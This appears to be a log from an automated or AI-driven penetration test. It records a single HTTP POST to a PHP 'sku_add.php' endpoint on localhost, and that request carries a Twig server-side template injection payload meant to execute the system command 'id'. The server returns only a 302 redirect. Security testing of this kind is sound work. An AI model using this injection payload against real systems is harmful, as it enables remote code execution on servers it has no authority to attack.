# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: ssti_rce_map_system_test
- **Call ID**: 3EP18btBrfJLmk0wPiccBKm3L6Z

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: sku={{['id']|map('system')|join}}&name=rce_test&description=test
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_add.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_add.php)
[info] request packet (342 bytes):
POST /sku_add.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 92

sku=%7B%7B%5B%27id%27%5D%7Cmap%28%27system%27%29%7Cjoin%7D%7D&name=rce_test&description=test
[info] remote 127.0.0.1:8081 is open
[info] dns: 214ns, connect: 123.837µs, server: 6.774178ms, total: 7.14461ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:342] saved to /home/djx/yakit-projects/temp/http-request-1688101262.txt
[info] response packet [size:202] saved to /home/djx/yakit-projects/temp/http-response-2506424446.txt
[info] response packet (202 bytes):
HTTP/1.1 302 Found
Date: Fri, 29 May 2026 14:33:51 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Location: sku_system.php
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
